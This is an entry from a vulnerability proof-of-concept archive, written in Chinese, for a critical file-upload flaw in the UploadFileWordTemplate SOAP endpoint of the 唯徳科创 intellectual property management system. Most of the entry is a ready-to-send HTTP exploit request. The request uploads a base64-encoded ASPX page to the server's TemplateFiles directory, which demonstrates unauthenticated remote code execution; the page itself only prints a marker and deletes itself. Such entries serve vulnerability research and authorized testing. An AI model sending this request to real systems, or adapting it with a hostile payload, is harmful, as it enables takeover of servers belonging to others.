---
title: 唯徳科创 知识产权管理系统 UploadFileWordTemplate 文件上传限制不当漏洞 可致远程代码执行
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 唯徳科创 知识产权管理系统
published: '2024-09-24'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12880
biupoc_url: https://poc.biu.life/ti/ujeQptcx6Nikde6ZDrW8WgzZghBhsOo17gbhkUPFFb0pwZASwYNElG7H5CTyjEKfbjQruTNU_3JbKpBdFNUz3JXiWNy0kBMye770msBI7KLhO4IYKoqvKRo6TgHango5JdlP-gRP6RomeQpU5bGk_UpvUHnydLUyzZOAD6Xxb6PYgGVnz3wh9KusBX9-QoE
references: []
---

# 唯徳科创 知识产权管理系统 UploadFileWordTemplate 文件上传限制不当漏洞 可致远程代码执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ujeQptcx6Nikde6ZDrW8WgzZghBhsOo17gbhkUPFFb0pwZASwYNElG7H5CTyjEKfbjQruTNU_3JbKpBdFNUz3JXiWNy0kBMye770msBI7KLhO4IYKoqvKRo6TgHango5JdlP-gRP6RomeQpU5bGk_UpvUHnydLUyzZOAD6Xxb6PYgGVnz3wh9KusBX9-QoE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：唯徳科创 知识产权管理系统
- **收录日期**：2024-09-24
- **PoC 状态**：Public

## 描述

唯徳科创 知识产权管理系统 UploadFileWordTemplate 文件上传限制不当漏洞 可致远程代码执行

## PoC

```http
POST /AutoUpdate/WSFM.asmx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 609
Content-Type: text/xml; charset=utf-8
Soapaction: "http://tempuri.org/UploadFileWordTemplate"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:99.0) Gecko/20100101 Firefox/99.0

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <UploadFileWordTemplate xmlns="http://tempuri.org/">
      <fileByteArray>PCVAUGFnZSBMYW5ndWFnZT0iQyMiJT48JVJlc3BvbnNlLldyaXRlKCJwYm95am5ucmZpcG1wbHN1a2RlY3p1ZHNlZnhteXdlIik7U3lzdGVtLklPLkZpbGUuRGVsZXRlKFJlcXVlc3QuUGh5c2ljYWxQYXRoKTslPg==</fileByteArray>
      <remotePath>/TemplateFiles/yrqhhj.aspx</remotePath>
    </UploadFileWordTemplate>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2024/2024_唯徳科创-知识产权管理系统-uploadfilewordtemplate-文件上传限制不当漏洞-可致远程代码执行.http`](../../pocs/2024/2024_唯徳科创-知识产权管理系统-uploadfilewordtemplate-文件上传限制不当漏洞-可致远程代码执行.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12880
- 无
